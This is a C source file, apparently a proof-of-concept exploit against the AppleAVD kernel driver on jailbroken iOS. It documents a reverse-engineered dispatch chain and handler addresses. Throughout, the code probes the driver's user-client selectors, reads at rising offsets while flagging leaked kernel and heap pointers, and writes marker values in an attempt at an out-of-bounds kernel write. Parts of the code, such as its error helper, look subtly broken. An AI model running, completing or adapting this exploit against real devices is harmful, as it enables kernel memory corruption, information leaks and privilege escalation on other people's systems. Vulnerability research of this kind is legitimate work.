// exploit_poc/avd_oob_exploit.c
// AppleAVD OOB Write Exploit PoC
// Target: com.apple.driver.AppleAVD / AppleAVDUserClient
// Handler: 0xfffffff0086671f4 — str w2, [x8, w1, UXTW #0x0]
//   x0 = self (target OSObject)
//   [x0+0x08] = buffer/array pointer
//   w1 = index (byte offset from dispatch_entry->field_0x38, MAY NOT be user-controlled)
//   w2 = value = scalarInput[1] (passes through x2, likely user-controlled)
//
// DISPATCH CHAIN (reverse engineered):
//   IOConnectCallMethod(conn, sel, {scalar0, scalar1}, ...)
//   → IOUserClient::externalMethod (extracts scalars from IOExternalMethodArguments)
//     → wrapper function (0x667fb0 / 0x6682a4 / 0x668598)
//       → dispatcher at 0x667330
//         → loads dispatch_entry from [object+0x08 + sel*8]
//         → entry->field_0x08 = target object
//         → entry->field_0x38 = w1 (the index, FIXED at initialization)
//         → calls target->vtable[0x10](target, w1=entry_param, w2=x2_pass_through)
//           → handler at 0x6671f4: *(int32*)(target+0x08 + w1) = w2
//
// KEY UNCERTAINTY: w1 (the array index) comes from dispatch entry field 0x38,
// which is INITIALIZED at driver load time. If fixed at 0, no OOB.
// w2 (the written value) passes through x2 from the externalMethod caller,
// likely scalarInput[1]. Only exploitable if w1 > array_size *or*
// the dispatch entry is modified per-call from scalarInput[0].
//
// Run on jailbroken iOS 27+ with com.apple.videotoolbox.hardwarevideodecoder entitlement.
// Without entitlement, IOServiceOpen will fail with kIOReturnNotEntitled.

#include <IOKit/IOKitLib.h>
#include <CoreFoundation/CoreFoundation.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <mach/mach.h>

#define IO_OBJECT_NULL ((io_object_t)0)

// The AVD IOService name
#define AVD_SERVICE_NAME "AppleAVD"
#define AVD_SERVICE_NAME_STR "com.apple.driver.AppleAVD"

// Dispatch at 0x667330 checks: cmp w1, #0x1 ; b.hi error
// Three known wrappers call this dispatcher: 0x667fb0, 0x6682a4, 0x668598
// Each wrapper may correspond to a different method group.
// The dispatcher itself accepts selectors 0 and 1 per call.
// If the externalMethod maps IOConnectCall selector S to
//   wrapper_idx = S / 2  and  inner_sel = S % 2,
// this supports up to 6 methods (0-5). We try 0-16 to be safe.

#define MAX_SEL_TRY 16

// Helps with struct IOKit types that are opaque on older SDKs
typedef struct IONotificationPort *IONotificationPortRef;

static io_connect_t g_conn = IO_OBJECT_NULL;

static void die(const char *msg) {
    fprintf(stderr, "[-] %s: %s (0x%x)\n", msg,
            mach_error_string(err_get_kern_return_code()), err_get_kern_return_code());
    exit(1);
}

// Connect to AVD IOService and open userclient
static io_connect_t open_avd_userclient(void) {
    io_service_t service = IO_OBJECT_NULL;
    io_connect_t conn = IO_OBJECT_NULL;
    kern_return_t kr;

    // Step 1: Find the AVD IOService
    CFMutableDictionaryRef matching = IOServiceMatching(AVD_SERVICE_NAME);
    if (!matching) {
        fprintf(stderr, "[-] IOServiceMatching failed\n");
        return IO_OBJECT_NULL;
    }

    // Set the class name to match the string "com.apple.driver.AppleAVD"
    // Actually IOServiceMatching searches by IOProviderClass, but AVD's class
    // is "AppleAVD" which matches the C++ class. The IORegistry entry name
    // might differ. Try both approaches.
    service = IOServiceGetMatchingService(kIOMasterPortDefault, matching);
    if (!service) {
        // Fallback: try matching by the bundle identifier
        CFStringRef bundleId = CFStringCreateWithCString(
            kCFAllocatorDefault, AVD_SERVICE_NAME_STR, kCFStringEncodingUTF8);
        CFDictionarySetValue(matching, CFSTR(kIOPropertyMatchKey), bundleId);
        CFRelease(bundleId);
        service = IOServiceGetMatchingService(kIOMasterPortDefault, matching);
    }

    if (!service) {
        fprintf(stderr, "[-] AVD IOService not found\n");
        return IO_OBJECT_NULL;
    }
    printf("[+] Found AVD service\n");

    // Step 2: Open a connection (userclient)
    kr = IOServiceOpen(service, mach_task_self(), 0, &conn);
    IOObjectRelease(service);
    if (kr != kIOReturnSuccess) {
        fprintf(stderr, "[-] IOServiceOpen failed: 0x%x\n", kr);
        return IO_OBJECT_NULL;
    }
    printf("[+] Opened AVD userclient (conn=0x%x)\n", conn);
    return conn;
}

// Enumerate available selectors with multiple calling conventions.
// The externalMethod may expect different scalar counts per method.
static void enumerate_selectors(io_connect_t conn) {
    printf("[*] Enumerating selectors 0..%d with 0..2 scalars...\n", MAX_SEL_TRY);
    for (uint32_t sel = 0; sel < MAX_SEL_TRY; sel++) {
        for (uint32_t n_scalars = 0; n_scalars <= 2; n_scalars++) {
            kern_return_t kr;
            uint64_t scalar_in[2] = {0, 0};
            uint64_t scalar_out[1] = {0};
            uint32_t out_count = 1;

            kr = IOConnectCallMethod(conn, sel,
                                     scalar_in, n_scalars,
                                     NULL, 0,
                                     scalar_out, &out_count,
                                     NULL, NULL);

            if (kr == kIOReturnSuccess) {
                printf("[+] Selector %u (%u scalar): SUCCESS (out=0x%llx)\n",
                       sel, n_scalars, scalar_out[0]);
            }
            // Also try structure input version (in case the handler expects struct)
            kr = IOConnectCallMethod(conn, sel,
                                     NULL, 0,
                                     scalar_in, sizeof(uint64_t) * n_scalars,
                                     scalar_out, &out_count,
                                     NULL, NULL);
            if (kr == kIOReturnSuccess) {
                printf("[+] Selector %u (%u bytes struct): SUCCESS (out=0x%llx)\n",
                       sel, (unsigned)(sizeof(uint64_t) * n_scalars), scalar_out[0]);
            }
        }
    }
}

// For each successful selector, try OOB read/write at increasing offsets.
// The handler uses w1 from dispatch_entry->field_0x38 (possibly fixed),
// and w2 from scalarInput[1] (passes through x2).
// We vary scalarInput[0] and scalarInput[1] and observe results.
static void try_exploit_at_selector(io_connect_t conn, uint32_t sel) {
    uint64_t val = 0;
    uint32_t out_cnt = 1;
    kern_return_t kr;

    // Test: does scalarInput[0] change what's read?
    printf("  Selector %u: reading at scalar[0]=0,4,8,100,1000\n", sel);
    uint64_t indices[] = {0, 4, 8, 16, 32, 64, 100, 1000, 10000, 0x100000};
    for (int i = 0; i < 10; i++) {
        out_cnt = 1;
        kr = IOConnectCallMethod(conn, sel,
                                 &indices[i], 1,
                                 NULL, 0,
                                 &val, &out_cnt,
                                 NULL, NULL);
        printf("    scalar[0]=%5llu: kr=0x%x val=0x%llx",
               indices[i], kr, val);
        if (kr == kIOReturnSuccess) {
            if (val >= 0xffffffe000000000ULL || val >= 0xffffff8000000000ULL)
                printf(" <-- KADDR");
            else if (val >= 0x100000000 && val <= 0x7fffffffffffffffULL)
                printf(" <-- HEAP");
        }
        printf("\n");
    }

    // Test write with scalarInput[1] as value
    printf("  Selector %u: write scalar[0]=0 scalar[1]=0xDEAD0000\n", sel);
    uint64_t in[2] = {0, 0xDEAD0000};
    kr = IOConnectCallMethod(conn, sel,
                             in, 2,
                             NULL, 0,
                             NULL, NULL,
                             NULL, NULL);
    printf("    kr=0x%x\n", kr);

    // Test: scalarInput[0] might NOT be the index;
    // maybe it's an argument to a different handler.
    // Try swapping scalarInput[0] and scalarInput[1].
    printf("  Selector %u: write scalar[0]=0xCAFE0000 scalar[1]=0\n", sel);
    in[0] = 0xCAFE0000; in[1] = 0;
    kr = IOConnectCallMethod(conn, sel,
                             in, 2,
                             NULL, 0,
                             NULL, NULL,
                             NULL, NULL);
    printf("    kr=0x%x\n", kr);
}

// Main exploit logic: try all valid selectors
static void exploit_all(io_connect_t conn) {
    printf("\n[*] === Probing known valid selectors ===\n");
    for (uint32_t sel = 0; sel < MAX_SEL_TRY; sel++) {
        // Quick-check with 0 scalars and no output
        kern_return_t kr;
        kr = IOConnectCallMethod(conn, sel,
                                 NULL, 0, NULL, 0,
                                 NULL, NULL, NULL, NULL);
        if (kr == kIOReturnSuccess) {
            printf("[+] Selector %u: valid (0-scalar call succeeded)\n", sel);
            try_exploit_at_selector(conn, sel);
        }
    }
}

int main(int argc, char **argv) {
    printf("=== AppleAVD OOB Write Exploit PoC ===\n");
    printf("    Target: %s\n\n", AVD_SERVICE_NAME_STR);

    g_conn = open_avd_userclient();
    if (!g_conn) {
        die("Failed to open AVD userclient\n");
    }

    // Phase 1: Enumerate selectors
    enumerate_selectors(g_conn);

    // Phase 2: Exploit each valid selector
    exploit_all(g_conn);

    // Cleanup
    IOServiceClose(g_conn);
    printf("\n[+] Done.\n");
    return 0;
}
